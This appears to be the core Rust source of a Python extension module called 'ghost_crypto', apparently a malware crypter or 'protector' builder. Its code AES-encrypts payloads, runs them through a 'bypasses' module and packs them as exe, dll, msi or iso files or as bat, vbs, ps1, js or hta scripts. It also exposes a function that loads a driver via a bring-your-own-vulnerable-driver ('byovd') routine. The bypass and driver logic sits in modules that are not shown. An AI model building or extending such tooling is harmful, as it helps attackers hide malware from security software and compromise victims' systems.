use aes::Aes256;
use cbc::{Decryptor, Encryptor};
use cipher::{block_padding::Pkcs7, BlockDecryptMut, BlockEncryptMut, KeyIvInit};
use pyo3::prelude::*;
use rand::Rng;
use sha2::{Digest, Sha256};
use uuid::Uuid;

mod bypasses;
mod driver;
mod formats;
mod packer;
mod utils;

#[pyfunction]
fn build_uuid() -> String {
    Uuid::new_v4().to_string()
}

#[pyfunction]
fn generate_key() -> String {
    let key: [u8; 32] = rand::thread_rng().gen();
    hex::encode(key)
}

#[pyfunction]
fn hash_payload(data: Vec<u8>) -> String {
    let mut hasher = Sha256::new();
    hasher.update(&data);
    format!("{:x}", hasher.finalize())
}

#[pyfunction]
fn encrypt_payload(data: Vec<u8>, key_hex: &str) -> PyResult<Vec<u8>> {
    let key = hex::decode(key_hex)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;
    if key.len() != 32 {
        return Err(PyErr::new::<pyo3::exceptions::PyValueError, _>(
            "Key must be 32 bytes",
        ));
    }

    let iv: [u8; 16] = rand::thread_rng().gen();
    let encryptor = Encryptor::<Aes256>::new_from_slices(&key, &iv)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;

    // Max padded ciphertext length for a 16-byte AES block is data.len() + 16
    let mut enc_buf = vec![0u8; data.len() + 16];
    let ct_slice = encryptor
        .encrypt_padded_b2b_mut::<Pkcs7>(&data, &mut enc_buf)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;

    let mut out = Vec::with_capacity(16 + ct_slice.len());
    out.extend_from_slice(&iv);
    out.extend_from_slice(ct_slice);
    Ok(out)
}

#[pyfunction]
fn decrypt_payload(data: Vec<u8>, key_hex: &str) -> PyResult<Vec<u8>> {
    if data.len() < 16 {
        return Err(PyErr::new::<pyo3::exceptions::PyValueError, _>(
            "Ciphertext too short",
        ));
    }
    let key = hex::decode(key_hex)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;
    let iv = &data[0..16];
    let ciphertext = &data[16..];

    let decryptor = Decryptor::<Aes256>::new_from_slices(&key, iv)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;

    let mut dec_buf = vec![0u8; ciphertext.len()];
    let pt_slice = decryptor
        .decrypt_padded_b2b_mut::<Pkcs7>(ciphertext, &mut dec_buf)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;

    Ok(pt_slice.to_vec())
}

#[pyfunction]
fn run_protector(payload: Vec<u8>, config: &str) -> PyResult<Vec<u8>> {
    let opt: serde_json::Value = serde_json::from_str(config)
        .map_err(|e| PyErr::new::<pyo3::exceptions::PyValueError, _>(e.to_string()))?;
    let bypass_opts = opt["bypasses"].clone();
    let format_str = opt["format"].as_str().unwrap_or("");

    let p1 = bypasses::apply_all(payload, &bypass_opts)?;

    let p2 = match format_str {
        "exe" => packer::pack_exe(p1.clone()),
        "dll" => packer::pack_dll(p1.clone()),
        "msi" => packer::pack_msi(p1.clone()),
        "iso" => packer::pack_iso(p1.clone(), None),
        _ => Ok(p1),
    }?;

    match format_str {
        "bat" | "vbs" | "ps1" | "js" | "hta" => {
            let script = formats::wrap(p2, format_str)?;
            Ok(script.into_bytes())
        }
        _ => Ok(p2),
    }
}

#[pyfunction]
fn load_driver(path: &str) -> bool {
    driver::load_byovd(path).unwrap_or(false)
}

#[pymodule]
fn ghost_crypto(_py: Python<'_>, m: &PyModule) -> PyResult<()> {
    m.add_function(wrap_pyfunction!(build_uuid, m)?)?;
    m.add_function(wrap_pyfunction!(generate_key, m)?)?;
    m.add_function(wrap_pyfunction!(hash_payload, m)?)?;
    m.add_function(wrap_pyfunction!(encrypt_payload, m)?)?;
    m.add_function(wrap_pyfunction!(decrypt_payload, m)?)?;
    m.add_function(wrap_pyfunction!(run_protector, m)?)?;
    m.add_function(wrap_pyfunction!(load_driver, m)?)?;
    Ok(())
}
